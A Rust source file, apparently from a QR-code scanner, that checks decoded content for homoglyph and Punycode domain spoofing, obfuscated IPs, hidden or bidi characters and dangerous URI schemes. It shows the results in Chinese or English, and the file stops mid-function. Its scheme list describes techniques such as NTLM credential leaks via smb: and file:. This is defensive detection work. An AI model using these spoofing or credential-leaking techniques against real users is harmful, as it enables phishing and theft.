//! Security analysis of decoded QR content.
//!
//! Nothing here ever *acts* on the content (no URL is opened, nothing is
//! executed). The goal is to show the user what the content really is:
//!  * homoglyph / look-alike characters in domains (Cyrillic `а` for `a`, accented Latin, full-width …)
//!  * Punycode (`xn--`) labels decoded so the real glyphs are visible
//!  * `user@host` spoofing, numeric/hex IPs, back-slashes, odd ports
//!  * dangerous URI schemes (`javascript:`, `data:`, `file:`, `ms-msdt:` …)
//!  * invisible / bidi-override / tag characters (Trojan-Source, ASCII smuggling)
//!  * content that looks like a shell command (ClickFix-style paste attacks)
//!
//! The result also contains a *display* string that is safe to render
//! (invisible characters are replaced with visible `⟦U+XXXX⟧` markers) and a
//! *copy* string with those characters removed.

use crate::confusables::{lookalike, script_bucket, script_name};
use crate::i18n::Lang;
use crate::tr;
use crate::punycode;
use crate::wipe::{Wipe, Wiped};
use std::fmt::Write as _;
use std::ops::Range;
use unicode_normalization::UnicodeNormalization;

#[derive(Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Debug)]
pub enum Severity {
    Warn,
    Danger,
}

#[derive(Clone, Debug)]
pub struct Finding {
    pub severity: Severity,
    pub text: String,
}

#[derive(Clone, Debug)]
pub struct Analysis {
    /// Content type label, e.g. "網址" / "URL".
    pub kind: String,
    pub findings: Vec<Finding>,
    /// Text that is safe to render.
    pub display: String,
    /// Suspicious ranges in `display`, as UTF-16 (start, len) pairs.
    pub highlights: Vec<(u32, u32)>,
    /// Text placed on the clipboard (hidden characters removed, CRLF newlines).
    pub copy_text: String,
    /// How many hidden characters were removed from `copy_text`.
    pub removed_on_copy: usize,
    pub truncated: bool,
    /// Value between `secret=` and the next `&` (2FA / TOTP seed), if any.
    pub secret: Option<String>,
    /// Content is a secret (otpauth URI or contains `secret=`): auto-wipe the display.
    pub is_secret: bool,
}

impl Analysis {
    pub fn level(&self) -> Option<Severity> {
        self.findings.iter().map(|f| f.severity).max()
    }
}

/// Upper bound of characters rendered (a QR code holds at most ~7 000).
pub const MAX_DISPLAY_CHARS: usize = 8000;
const MAX_LIST: usize = 6;

/// Characters that are invisible, change text direction, or are otherwise
/// used to hide or reorder what the user sees. A variation selector counts as
/// hidden on its own; `chars` knows the ones that belong to an emoji.
pub fn is_hidden(c: char) -> bool {
    match c {
        '\n' | '\t' | '\r' => false,
        _ if c.is_control() => true, // C0/C1 controls, ESC, DEL
        '\u{00AD}' | '\u{034F}' | '\u{061C}' | '\u{115F}' | '\u{1160}' | '\u{17B4}'
        | '\u{17B5}' | '\u{180B}'..='\u{180E}' | '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}'
        | '\u{2028}' | '\u{2029}' | '\u{2060}'..='\u{206F}' | '\u{2800}' | '\u{3164}'
        | '\u{FE00}'..='\u{FE0F}' | '\u{FEFF}'
        | '\u{FFA0}' | '\u{FFF9}'..='\u{FFFB}' | '\u{1D173}'..='\u{1D17A}'
        | '\u{E0000}'..='\u{E007F}' | '\u{E0100}'..='\u{E01EF}' => true,
        _ => false,
    }
}

/// Non-ASCII characters with the Unicode property Emoji (Unicode 17.0), neighbouring
/// astral ranges merged. U+FE0E / U+FE0F after one of these select its text or emoji form.
const EMOJI: &[(u32, u32)] = &[
    (0xA9, 0xA9), (0xAE, 0xAE), (0x203C, 0x203C), (0x2049, 0x2049), (0x2122, 0x2122), (0x2139, 0x2139),
    (0x2194, 0x2199), (0x21A9, 0x21AA), (0x231A, 0x231B), (0x2328, 0x2328), (0x23CF, 0x23CF),
    (0x23E9, 0x23F3), (0x23F8, 0x23FA), (0x24C2, 0x24C2), (0x25AA, 0x25AB), (0x25B6, 0x25B6),
    (0x25C0, 0x25C0), (0x25FB, 0x25FE), (0x2600, 0x2604), (0x260E, 0x260E), (0x2611, 0x2611),
    (0x2614, 0x2615), (0x2618, 0x2618), (0x261D, 0x261D), (0x2620, 0x2620), (0x2622, 0x2623),
    (0x2626, 0x2626), (0x262A, 0x262A), (0x262E, 0x262F), (0x2638, 0x263A), (0x2640, 0x2640),
    (0x2642, 0x2642), (0x2648, 0x2653), (0x265F, 0x2660), (0x2663, 0x2663), (0x2665, 0x2666),
    (0x2668, 0x2668), (0x267B, 0x267B), (0x267E, 0x267F), (0x2692, 0x2697), (0x2699, 0x2699),
    (0x269B, 0x269C), (0x26A0, 0x26A1), (0x26A7, 0x26A7), (0x26AA, 0x26AB), (0x26B0, 0x26B1),
    (0x26BD, 0x26BE), (0x26C4, 0x26C5), (0x26C8, 0x26C8), (0x26CE, 0x26CF), (0x26D1, 0x26D1),
    (0x26D3, 0x26D4), (0x26E9, 0x26EA), (0x26F0, 0x26F5), (0x26F7, 0x26FA), (0x26FD, 0x26FD),
    (0x2702, 0x2702), (0x2705, 0x2705), (0x2708, 0x270D), (0x270F, 0x270F), (0x2712, 0x2712),
    (0x2714, 0x2714), (0x2716, 0x2716), (0x271D, 0x271D), (0x2721, 0x2721), (0x2728, 0x2728),
    (0x2733, 0x2734), (0x2744, 0x2744), (0x2747, 0x2747), (0x274C, 0x274C), (0x274E, 0x274E),
    (0x2753, 0x2755), (0x2757, 0x2757), (0x2763, 0x2764), (0x2795, 0x2797), (0x27A1, 0x27A1),
    (0x27B0, 0x27B0), (0x27BF, 0x27BF), (0x2934, 0x2935), (0x2B05, 0x2B07), (0x2B1B, 0x2B1C),
    (0x2B50, 0x2B50), (0x2B55, 0x2B55), (0x3030, 0x3030), (0x303D, 0x303D), (0x3297, 0x3297),
    (0x3299, 0x3299), (0x1F004, 0x1F004), (0x1F0CF, 0x1F0CF), (0x1F170, 0x1F171), (0x1F17E, 0x1F17F),
    (0x1F18E, 0x1F18E), (0x1F191, 0x1F19A), (0x1F1E6, 0x1F1FF), (0x1F201, 0x1F202), (0x1F21A, 0x1F21A),
    (0x1F22F, 0x1F22F), (0x1F232, 0x1F23A), (0x1F250, 0x1F251), (0x1F300, 0x1F64F), (0x1F680, 0x1F6FF),
    (0x1F7E0, 0x1F7F0), (0x1F90C, 0x1F9FF), (0x1FA70, 0x1FAFF),
];

fn is_emoji(c: char) -> bool {
    let c = c as u32;
    EMOJI.iter().any(|&(from, to)| (from..=to).contains(&c))
}

/// The characters of `s` with their byte offsets and whether each one is hidden. A single
/// U+FE0E / U+FE0F after an emoji, and U+FE0F in a keycap (`1` U+FE0F U+20E3), is not.
fn chars(s: &str) -> impl Iterator<Item = (usize, char, bool)> + '_ {
    let mut prev = None;
    s.char_indices().map(move |(i, c)| {
        let ordinary = match (prev.replace(c), c) {
            (Some(p), '\u{FE0E}' | '\u{FE0F}') if is_emoji(p) => true,
            (Some('0'..='9' | '#' | '*'), '\u{FE0F}') => s[i + c.len_utf8()..].starts_with('\u{20E3}'),
            _ => false,
        };
        (i, c, !ordinary && is_hidden(c))
    })
}

fn is_bidi(c: char) -> bool {
    matches!(c, '\u{061C}' | '\u{200E}' | '\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}')
}

/// `format!` in a buffer of the exact size, so that growing leaves no partial copies.
macro_rules! text {
    ($($arg:tt)*) => { exact(format_args!($($arg)*)) };
}

fn exact(args: std::fmt::Arguments) -> String {
    struct Len(usize);
    impl std::fmt::Write for Len {
        fn write_str(&mut self, s: &str) -> std::fmt::Result {
            self.0 += s.len();
            Ok(())
        }
    }
    let mut len = Len(0);
    let _ = len.write_fmt(args);
    let mut out = String::with_capacity(len.0);
    let _ = out.write_fmt(args);
    out
}

/// Longest marker `⟦U+XXXXXX⟧` that stands for a hidden character, in bytes.
const MARKER_LEN: usize = 14;

/// Render a single char for a message, never emitting an invisible one.
fn show_char(c: char) -> Wiped<String> {
    Wiped(if is_hidden(c) || c.is_whitespace() { text!("⟦U+{:04X}⟧", c as u32) } else { text!("{c}") })
}

/// Render a substring for a message: hidden chars made visible, length capped.
fn show_str(s: &str, max: usize) -> Wiped<String> {
    let mut out = Wiped(String::with_capacity(s.len().min(max) * MARKER_LEN + '…'.len_utf8()));
    for (n, (_, c, hidden)) in chars(s).enumerate() {
        if n >= max {
            out.push('…');
            break;
        }
        if hidden {
            out.push_str(&show_char(c));
        } else {
            out.push(c);
        }
    }
    out
}

fn describe(c: char, lang: Lang) -> String {
    let (shown, code, script) = (show_char(c), c as u32, script_name(c, lang));
    match lookalike(c) {
        Some(a) => tr!(lang, text!("「{shown}」U+{code:04X} {script}，看起來像「{a}」"), text!("“{shown}” U+{code:04X} {script}, looks like “{a}”")),
        None => tr!(lang, text!("「{shown}」U+{code:04X} {script}"), text!("“{shown}” U+{code:04X} {script}")),
    }
}

fn join_capped(items: &[String], lang: Lang) -> Wiped<String> {
    let sep = lang.pick("；", "; ");
    let shown = &items[..items.len().min(MAX_LIST)];
    let more = if items.len() > shown.len() { tr!(lang, text!("…等共 {} 個", items.len()), text!("… ({} in total)", items.len())) } else { String::new() };
    let mut out = Wiped(String::with_capacity(shown.iter().map(|s| s.len() + sep.len()).sum::<usize>() + more.len()));
    for (n, item) in shown.iter().enumerate() {
        if n > 0 {
            out.push_str(sep);
        }
        out.push_str(item);
    }
    out.push_str(&more);
    out
}

struct Ctx {
    lang: Lang,
    findings: Vec<Finding>,
    marks: Vec<Range<usize>>, // byte ranges in the raw text
}

impl Ctx {
    fn add(&mut self, severity: Severity, text: impl Into<String>) {
        let text = Wiped(text.into());
        if !self.findings.iter().any(|f| f.text == *text) {
            self.findings.push(Finding { severity, text: text.take() });
        }
    }
    fn mark(&mut self, r: Range<usize>) {
        if r.start < r.end {
            self.marks.push(r);
        }
    }
}

impl Ctx {
    fn word_after_domain(&mut self, word: Option<Wiped<String>>) {
        if let Some(word) = word {
            self.add(Severity::Warn, tr!(self.lang, text!("網域後的文字「{word}」可能被視為網址的一部分"), text!("The text “{word}” after the domain may be read as part of the address")));
        }
    }
}

const DANGEROUS_SCHEMES: &[(&str, &str, &str)] = &[
    ("javascript", "javascript: 會直接執行程式碼", "javascript: runs code directly"),
    ("vbscript", "vbscript: 會直接執行程式碼", "vbscript: runs code directly"),
    ("data", "data: 可內嵌整個網頁或檔案，常用於釣魚與繞過網址檢查", "data: can embed a whole page or file; common in phishing and to bypass URL checks"),
    ("file", "file: 指向本機或網路共用檔案，可能洩漏 Windows 認證或開啟執行檔", "file: points to local or network files; may leak Windows credentials or open executables"),
    ("smb", "smb: 會連線到網路共用，可能洩漏 Windows 認證 (NTLM)", "smb: connects to a network share; may leak Windows credentials (NTLM)"),
    ("search-ms", "search-ms: 會開啟檔案總管並顯示遠端檔案，常見於惡意程式散布", "search-ms: opens Explorer showing remote files; used to spread malware"),
    ("search", "search: 會開啟檔案總管並顯示遠端檔案", "search: opens Explorer showing remote files"),
    ("shell", "shell: 會開啟 Windows 系統資料夾或程式", "shell: opens Windows system folders or programs"),
    ("hcp", "hcp: 說明中心協定，曾被用於遠端執行漏洞", "hcp: Help Center protocol, used in remote-code-execution exploits"),
    ("mk", "mk: 舊式 IE 協定，可存取本機檔案", "mk: legacy IE protocol with local file access"),
    ("its", "its: 舊式說明檔協定，可存取本機檔案", "its: legacy help-file protocol with local file access"),
    ("ms-its", "ms-its: 舊式說明檔協定，可存取本機檔案", "ms-its: legacy help-file protocol with local file access"),
    ("res", "res: 可讀取本機程式資源", "res: reads resources of local programs"),
    ("jar", "jar: 可存取壓縮檔內容", "jar: accesses archive contents"),
    ("intent", "intent: 會啟動應用程式", "intent: launches apps"),
];

fn web_scheme(s: &str) -> bool {
    matches!(s, "http" | "https" | "ftp" | "ws" | "wss")
}

/// Characters that WHATWG URL parsers silently drop.
fn is_dropped(c: char) -> bool {
    matches!(c, '\t' | '\n' | '\r')
}

/// Index of ':' that ends a URI scheme, if `s` begins with one.
fn scheme_end(s: &str) -> Option<usize> {
    let p = s.find(':')?;
    if p == 0 || p > 40 {
        return None;
    }
    let cand = &s[..p];
    let mut chars = cand.chars();
    let first = chars.next()?;
    if !first.is_alphabetic() {
        return None;
    }
    if chars.all(|c| c.is_alphanumeric() || matches!(c, '+' | '-' | '.')) {
        Some(p)
    } else {
        None
    }
}

/// Parse an IPv4-ish host. `Some(true)` = normal dotted decimal,
/// `Some(false)` = obfuscated (integer, hex, octal, short form).
fn ip_kind(host: &str) -> Option<bool> {
    let h = host.trim_end_matches('.');
    if h.is_empty() || !h.chars().all(|c| c.is_ascii_hexdigit() || c == '.' || c == 'x' || c == 'X') {
        return None;
    }
    let parts: Vec<&str> = h.split('.').collect();
    if parts.len() > 4 {
        return None;
    }
    let mut standard = parts.len() == 4;
    for p in &parts {
        if p.is_empty() {
            return None;
        }
        if let Some(hex) = p.strip_prefix("0x").or_else(|| p.strip_prefix("0X")) {
            if !hex.chars().all(|c| c.is_ascii_hexdigit()) {
                return None;
            }
            standard = false;
        } else if p.chars().all(|c| c.is_ascii_digit()) {
            if p.len() > 1 && p.starts_with('0') {
                standard = false; // octal
            } else if p.parse::<u64>().map(|v| v > 255).unwrap_or(true) {
                standard = false;
            }
        } else {
            return None;
        }
    }
    Some(standard)
}

fn check_host(ctx: &mut Ctx, host: &str, off: usize) {
    if host.is_empty() {
        return;
    }
    if host.contains('%') {
        ctx.add(Severity::Danger, tr!(ctx.lang, "主機名稱含 % 編碼，可能用來隱藏真實網域", "The host name contains %-encoding, which can hide the real domain"));
        for (i, c) in host.char_indices().filter(|(_, c)| *c == '%') {
            ctx.mark(off + i..off + i + c.len_utf8());
        }
    }
    // text may follow without white space in between
    let ip = host.split(|c| no_host_char(c) || is_cjk_punctuation(c)).next().unwrap_or("");
    let ip = ip.trim_end_matches(|c: char| c.is_ascii_digit()).strip_suffix(':').unwrap_or(ip);
    match ip_kind(ip) {
        Some(true) => ctx.add(Severity::Warn, tr!(ctx.lang, text!("直接連到 IP 位址 {}，而不是網域名稱", show_str(ip, 40)), text!("Connects straight to the IP address {} instead of a domain name", show_str(ip, 40)))),
        Some(false) => {
            ctx.add(
                Severity::Danger,
                tr!(ctx.lang, text!("「{}」是以整數／十六進位／八進位等非標準格式表示的 IP 位址，常用來隱藏真實目的地", show_str(ip, 40)), text!("“{}” is an IP address in a non-standard form (integer / hex / octal), often used to hide the real destination", show_str(ip, 40))),
            );
            ctx.mark(off..off + ip.len());
        }
        None => {}
    }

    // Non-ASCII characters directly in the host
    let mut look = Wiped(Vec::new());
    let mut other = Wiped(Vec::new());
    for (i, c) in host.char_indices() {
        if !c.is_ascii() {
            ctx.mark(off + i..off + i + c.len_utf8());
            // '・' is allowed in Japanese domains
            if lookalike(c).is_some() || is_cjk_punctuation(c) && !matches!(c, '・' | '･') {
                look.push(describe(c, ctx.lang));
            } else {
                other.push(describe(c, ctx.lang));
            }
        }
    }
    if !look.is_empty() {
        ctx.add(
            Severity::Danger,
            tr!(ctx.lang, text!("網域含外觀近似英文的特殊字元（同形字仿冒）：{}", join_capped(&look, ctx.lang)), text!("The domain contains characters that imitate English letters (homoglyph spoofing): {}", join_capped(&look, ctx.lang))),
        );
    }
    if !other.is_empty() {
        ctx.add(
            Severity::Warn,
            tr!(ctx.lang, text!("網域含非英文字元（國際化網域）：{}，請確認是你預期的網站", join_capped(&other, ctx.lang)), text!("The domain contains non-English characters (internationalized domain): {} – make sure it is the site you expect", join_capped(&other, ctx.lang))),
        );
    }

    // Per-label checks: mixed scripts, Punycode
    let mut pos = 0usize;
    for label in host.split('.') {
        let loff = off + pos;
        pos += label.len() + 1;
        if label.is_empty() {
            continue;
        }
        if mixed_script(label) {
            ctx.add(
                Severity::Danger,
                tr!(ctx.lang, text!("網域片段「{}」混用多種文字（例如英文＋西里爾字母），幾乎可確定是仿冒", show_str(label, 40)), text!("The domain label “{}” mixes writing systems (e.g. Latin + Cyrillic) – almost certainly a fake", show_str(label, 40))),
            );
            ctx.mark(loff..loff + label.len());
        }
        if label.len() > 4 && label.is_char_boundary(4) && label[..4].eq_ignore_ascii_case("xn--") {
            ctx.mark(loff..loff + label.len());
            match punycode::decode(&label[4..]).map(Wiped) {
                None => ctx.add(Severity::Danger, tr!(ctx.lang, text!("無效的 Punycode 網域片段「{}」", show_str(label, 60)), text!("Invalid Punycode label “{}”", show_str(label, 60)))),
                Some(u) => {
                    let lk: Wiped<Vec<String>> = Wiped(u.chars().filter(|c| lookalike(*c).is_some()).map(|c| describe(c, ctx.lang)).collect());
                    if !lk.is_empty() || mixed_script(&u) || u.chars().any(is_hidden) {
                        let detail = if lk.is_empty() { Wiped(ctx.lang.pick("混用多種文字", "mixed writing systems").to_string()) } else { join_capped(&lk, ctx.lang) };
                        ctx.add(
                            Severity::Danger,
                            tr!(
                                ctx.lang,
                                text!("Punycode 網域「{}」實際顯示為「{}」：{}（同形字仿冒）", show_str(label, 60), show_str(&u, 60), detail),
                                text!("The Punycode label “{}” actually displays as “{}”: {} (homoglyph spoofing)", show_str(label, 60), show_str(&u, 60), detail)
                            ),
                        );
                    } else {
                        ctx.add(
                            Severity::Warn,
                            tr!(
                                ctx.lang,
                                text!("Punycode 網域「{}」解碼後為「{}」（國際化網域），請確認是你預期的網站", show_str(label, 60), show_str(&u, 60)),
                                text!("The Punycode label “{}” decodes to “{}” (internationalized domain) – make sure it is the site you expect", show_str(label, 60), show_str(&u, 60))
                            ),
                        );
                    }
                }
            }
        }
    }
    if host.contains("..") {
        ctx.add(Severity::Warn, tr!(ctx.lang, "網域中有連續的「..」，格式異常", "The domain contains “..” – malformed"));
    }
}

fn mixed_script(s: &str) -> bool {
    let mut seen = 0u8;
    for c in s.chars() {
        let b = script_bucket(c);
        if b == 0 {
            continue;
        }
        if seen == 0 {
            seen = b;
        } else if seen != b {
            return true;
        }
    }
    false
}

/// Analyse a web-style URL `s` that starts at byte `off` of the text that marks refer to.
/// `address`: the '@' is that of a mail or payment address, not of a user name.
fn check_web(ctx: &mut Ctx, s: &str, off: usize, scheme: Option<&str>, rest_start: usize, address: bool) {
    if scheme == Some("http") {
        ctx.add(Severity::Warn, tr!(ctx.lang, "使用未加密的 http://，傳輸內容可能被竄改或監聽", "Uses unencrypted http:// – the traffic can be read or altered"));
    }
    let rest = &s[rest_start..];
    let n_slash = rest.chars().take_while(|c| *c == '/' || *c == '\\').count(); // ASCII → bytes == chars
    if rest[..n_slash].contains('\\') {
        ctx.add(Severity::Danger, tr!(ctx.lang, "網址用反斜線「\\」代替「/」，瀏覽器會自動轉換，常用來繞過檢查", "The URL uses back-slashes “\\” instead of “/”; browsers convert them, a common way to bypass checks"));
        ctx.mark(off + rest_start..off + rest_start + n_slash);
    } else if scheme.is_some() && n_slash != 2 {
        ctx.add(Severity::Warn, tr!(ctx.lang, "網址開頭的斜線格式不標準", "Unusual slashes after the scheme"));
    }
    let a_start = rest_start + n_slash;
    let a_len = s[a_start..].find(['/', '\\', '?', '#']).unwrap_or(s.len() - a_start);
    let authority = &s[a_start..a_start + a_len];

    let (host_part, hp_off) = match authority.rfind('@') {
        Some(at) => {
            let user = &authority[..at];
            let real = &authority[at + 1..];
            if !address {
                ctx.add(
                    Severity::Danger,
                    tr!(
                        ctx.lang,
                        text!("網址含「@」：瀏覽器實際會前往「{}」，前面的「{}」只是帳號欄位，常被用來偽裝成知名網站", show_str(real, 60), show_str(user, 60)),
                        text!("The URL contains “@”: the browser actually goes to “{}”; “{}” before it is only a user name, often used to impersonate well-known sites", show_str(real, 60), show_str(user, 60))
                    ),
                );
                ctx.mark(off + a_start..off + a_start + at + 1);
            }
            (real, a_start + at + 1)
        }
        None => {
            // a browser drops a line break in the host, other readers end the URL at any white space
            let word = authority.split(char::is_whitespace).next().unwrap_or("");
            match domain_before_text(word).and(domain_before_text(authority)) {
                Some((end, word)) => {
                    ctx.word_after_domain(word);
                    (&authority[..end], a_start)
                }
                None => (authority, a_start),
            }
        }
    };

    let (host, host_rel) = if let Some(stripped) = host_part.strip_prefix('[') {
        ctx.add(Severity::Warn, tr!(ctx.lang, "主機是 IPv6 位址，而不是網域名稱", "The host is an IPv6 address instead of a domain name"));
        (stripped.split(']').next().unwrap_or(""), hp_off + 1)
    } else {
        let port = host_part.rfind(':').map(|c| (c, host_part[c + 1..].split(no_host_char).next().unwrap_or("")));
        match port {
            Some((c, port)) if port.chars().all(|d| d.is_ascii_digit()) => {
                if !port.is_empty() && port != "80" && port != "443" {
                    ctx.add(Severity::Warn, tr!(ctx.lang, text!("使用非標準連接埠 :{port}"), text!("Uses the non-standard port :{port}")));
                }
                (if c + 1 + port.len() == host_part.len() { &host_part[..c] } else { host_part }, hp_off)
            }
            _ => (host_part, hp_off),
        }
    };

    if host.is_empty() && scheme.map(web_scheme).unwrap_or(true) {
        ctx.add(Severity::Danger, tr!(ctx.lang, "網址沒有主機名稱，格式異常", "The URL has no host name – malformed"));
    }
    check_host(ctx, host, off + host_rel);

    if s.len() > 2000 {
        ctx.add(Severity::Warn, tr!(ctx.lang, "網址非常長，可能夾帶大量隱藏參數", "Very long URL – may carry many hidden parameters"));
    }
}

fn check_mailto(ctx: &mut Ctx, s: &str, off: usize, rest_start: usize) {
    let body = &s[rest_start..];
    let addrs = body.split('?').next().unwrap_or("");
    let mut pos = rest_start;
    for addr in addrs.split(',') {
        if let Some(at) = addr.rfind('@') {
            check_host(ctx, &addr[at + 1..], off + pos + at + 1);
        }
        pos += addr.len() + 1;
    }
}

/// The content the way its reader sees it, so that one scanner finds the URLs in every
/// content type: escapes are resolved, folded lines joined, and '\n' stands for whatever
/// ends a value.
struct View {
    text: Wiped<String>,
    /// ASCII-lowercase `text`, same byte offsets.
    lower: Wiped<String>,
    /// Range in the raw text that every byte of `text` stands for.
    at: Vec<Range<usize>>,
    /// Free text: `http://` without a host is reported here, not where a form was left empty.
    plain: bool,
    /// Fields, with the character after the name, that hold a mail or payment address such
    /// as `www.shop@bank`. Anywhere else the '@' of `www.name@host` belongs to a URL.
    addresses: &'static [&'static str],
}

/// How the content itself is a web URL, from the first character on.
#[derive(Clone, Copy)]
enum Web {
    No,
    Yes,
    /// Tabs or line breaks before the host, which browsers drop. They are dropped up to this
    /// byte of the raw text, the end of the authority; a URL may follow after a later one.
    Broken(usize),
}

impl View {
    fn of(raw: &str, upper_t: &str, web: Web) -> View {
        let is = |prefixes: &[&str]| prefixes.iter().any(|p| upper_t.starts_with(p));
        let folded = is(&["BEGIN:V"]);
        let records = is(&["MECARD:", "WIFI:", "MEBKM:", "MATMSG:"]);
        let lead = raw.len() - raw.trim_start().len();
        let scheme = scheme_end(upper_t);
        let uri = scheme.map(|p| p + 1).filter(|_| matches!(web, Web::No) && !records);
        // The parameters of a URI, each decoded once: [query, len). Those of a web URL inside it are its own.
        let end = upper_t.len();
        let mark = upper_t.find('?').unwrap_or(end);
        let query = uri.map_or(end, |p| {
            let head = &upper_t[p..mark];
            if is(&["SMS:", "MMS:"]) {
                upper_t.find(['?', '&']).unwrap_or(end) // sms:number&body= is common
            } else if is(&["MAILTO:", "GEO:", "OTPAUTH"])
                || !(head.contains(char::is_whitespace) || has_web_scheme(head) || head.contains("WWW.") || is(&["SMSTO:", "MMSTO:"]) && head.contains(':'))
            {
                mark
            } else {
                end
            }
        });
        // and the part before them, where it is text of its own
        let label = if is(&["OTPAUTH"]) { mark } else { 0 };
        let path = uri.filter(|&p| label > 0 || is(&["MAILTO:"]) || upper_t[p..].starts_with("//") && !has_web_scheme(&upper_t[p..mark]));
        let (query, label) = (lead + query, lead + label);
        let encoded = |i: usize| i >= query || i < lead + mark && path.is_some_and(|p| i >= lead + p);
        // a web URL is taken as it is; escapes can only be in the text after it
        let escapes = if matches!(web, Web::No) { 0 } else { raw[lead..].find(' ').map_or(raw.len(), |e| lead + e) };
        let header = if records { scheme.map(|p| lead + p) } else { None };

        let mut text = Wiped(String::with_capacity(raw.len())); // nothing below gets longer
        let mut at = Vec::with_capacity(raw.len());
        let mut field = 0; // start of the current one in `text`
        let mut i = 0;
        while let Some(c) = raw[i..].chars().next() {
            let rest = &raw[i..];
            let (shown, len) = if matches!(web, Web::Broken(end) if (lead..end).contains(&i)) && is_dropped(c) {
                (None, 1)
            } else if let Some(fold) = folded.then(|| fold_len(rest)).flatten() {
                (None, fold)
            } else if let (true, Some(e)) = (i >= escapes, escaped(rest)) {
                (Some(e), 2)
            } else {
                let (d, len) = percent_char(rest).filter(|_| encoded(i)).unwrap_or((c, c.len_utf8()));
                let ends_field = match c {
                    ';' => records,
                    '&' | '?' => i == query || c == '&' && i > query,
                    // ATTENDEE;CN=www.example.com:mailto:…
                    ':' if folded => starts_with(rest, ":mailto:") && ["ATTENDEE", "ORGANIZER"].iter().any(|n| starts_with(&text[field..], n)),
                    // `issuer:account` of an otpauth URI is not a host
                    ':' | '%' if d == ':' && i < label => !(rest[len..].starts_with('/') || starts_with(&rest[len..], "%2F")),
                    ':' => header == Some(i),
                    _ => false,
                };
                // only the end of a field may look like one
                (Some(if ends_field { '\n' } else if d == '\n' && !folded { ' ' } else { d }), len)
            };
            if let Some(shown) = shown {
                text.push(shown);
                at.resize(text.len(), i..i + len);
                if shown == '\n' {
                    field = text.len();
                }
            }
            i += len;
        }
        let addresses: &[&str] = if is(&["BEGIN:VCARD", "MECARD:"]) {
            &["email:", "email;"]
        } else if is(&["MATMSG:"]) {
            &["to:"]
        } else if is(&["MAILTO:"]) {
            &["mailto:", "to=", "cc=", "bcc="]
        } else if folded {
            &["mailto:"]
        } else if uri.is_some() {
            &["pa="]
        } else {
            &[]
        };
        let lower = Wiped(text.to_ascii_lowercase());
        View { text, lower, at, plain: matches!(web, Web::No) && scheme.is_none(), addresses }
    }

    /// Whether `field`, up to a `www.name@host` in it, is one that holds addresses.
    fn is_address(&self, field: &str) -> bool {
        let field = field.trim_start();
        let name = field.find([':', ';', '=']).map_or("", |n| &field[..=n]);
        // item1.EMAIL
        self.addresses.iter().any(|a| name.strip_suffix(a).is_some_and(|group| group.is_empty() || a.starts_with("email") && group.ends_with('.')))
    }

    /// Translate the marks added since `from` back to the raw text.
    fn translate(&self, marks: &mut [Range<usize>]) {
        for m in marks {
            *m = self.at[m.start].start..self.at[m.end - 1].end;
        }
    }

    /// Check every URL. The one at `checked`, if any, has been checked as a whole.
    fn scan(&self, ctx: &mut Ctx, checked: Option<usize>) {
        let (text, lower) = (self.text.as_str(), self.lower.as_str());
        let marks = ctx.marks.len();
        let mut field = 0; // start of the current value, with its name
        let mut i = 0;
        while i < text.len() {
            if text.as_bytes()[i] == b'\n' {
                field = i + 1;
            }
            let Some((scheme, p)) = url_at(lower, i) else {
                i += 1;
                continue;
            };
            let a = skip_slashes(text, i + p);
            let stop = authority_end(text, i, a);
            let authority = &text[a..stop];
            if let Some((n, word)) = domain_before_text(authority) {
                ctx.word_after_domain(word);
                check_web(ctx, &text[i..a + n], i, scheme, p, false); // equal findings are listed once
                i = a + n; // the text may hold another URL
                continue;
            }
            let at = authority.contains('@');
            let host_end = if at { stop } else { a + authority.trim_end_matches(|c| c == ':' || no_host_char(c)).len() };
            let path = host_end > a && text[stop..].starts_with(['/', '\\', '?', '#']);
            // https://a.example,https://b.example
            let next = if path { WEB_SCHEMES.iter().filter_map(|s| lower[a..stop].strip_suffix(s)).map(|h| a + h.len()).find(|&n| url_at(lower, n).is_some()) } else { None };
            // A URL in the path or query of a web page is only a parameter of it.
            let end = if path && next.is_none() && matches!(scheme, None | Some("http" | "https")) {
                text[stop..].find(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '<' | '>')).map_or(text.len(), |e| stop + e)
            } else {
                stop
            };
            let empty = self.plain && matches!(scheme, Some("http" | "https"));
            if checked != Some(i) && (host_end > a || empty) {
                let url = &text[i..if path { end } else { host_end }];
                check_web(ctx, url, i, scheme, p, at && !path && scheme.is_none() && self.is_address(&lower[field..i]));
            }
            i = next.unwrap_or(end).max(i + 1);
        }
        self.translate(&mut ctx.marks[marks..]);
    }
}

/// The character that `s` starts with in its escaped form: vCard, MECARD and JSON.
fn escaped(s: &str) -> Option<char> {
    s.strip_prefix('\\')?.chars().next().filter(|c| matches!(c, ':' | ';' | ',' | '/'))
}

/// Length of a line break that continues a vCard or iCalendar line, if `s` starts with one.
fn fold_len(s: &str) -> Option<usize> {
    let br = if s.starts_with("\r\n") { 2 } else if s.starts_with(['\r', '\n']) { 1 } else { return None };
    s[br..].starts_with([' ', '\t']).then_some(br + 1)
}

/// The character that `s` starts with in percent-encoded UTF-8, and the encoded length.
fn percent_char(s: &str) -> Option<(char, usize)> {
    let b = s.as_bytes();
    let hex = |i: usize| b.get(i).and_then(|b| (*b as char).to_digit(16));
    let mut buf = [0u8; 4];
    for n in 0..4 {
        if b.get(3 * n) != Some(&b'%') {
            return None;
        }
        buf[n] = (hex(3 * n + 1)? * 16 + hex(3 * n + 2)?) as u8;
        if let Ok(d) = std::str::from_utf8(&buf[..=n]) {
            return Some((d.chars().next()?, 3 * n + 3));
        }
    }
    None
}

/// `prefix` is ASCII; its case does not matter.
fn starts_with(s: &str, prefix: &str) -> bool {
    s.get(..prefix.len()).is_some_and(|h| h.eq_ignore_ascii_case(prefix))
}

const WEB_SCHEMES: [&str; 5] = ["https:", "http:", "ftp:", "wss:", "ws:"];

fn has_web_scheme(upper: &str) -> bool {
    ["HTTP:", "HTTPS:", "FTP:"].iter().any(|s| upper.contains(s))
}

/// A URL that starts at byte `i`: its scheme (`None` for a bare `www.`) and the length up to
/// and including the ':'.
fn url_at(lower: &str, i: usize) -> Option<(Option<&'static str>, usize)> {
    let b = &lower.as_bytes()[i..];
    if b.starts_with(b"www.") {
        return Some((None, 0));
    }
    let scheme = WEB_SCHEMES.into_iter().find(|s| b.starts_with(s.as_bytes()))?;
    let rest = &b[scheme.len()..];
    let slash = matches!(rest, [b'/' | b'\\', ..]);
    let found = if scheme.starts_with("http") {
        slash || is_host(rest)
    } else {
        // sftp: is not ftp:, while a prefix directly before http(s) is no reason to skip it
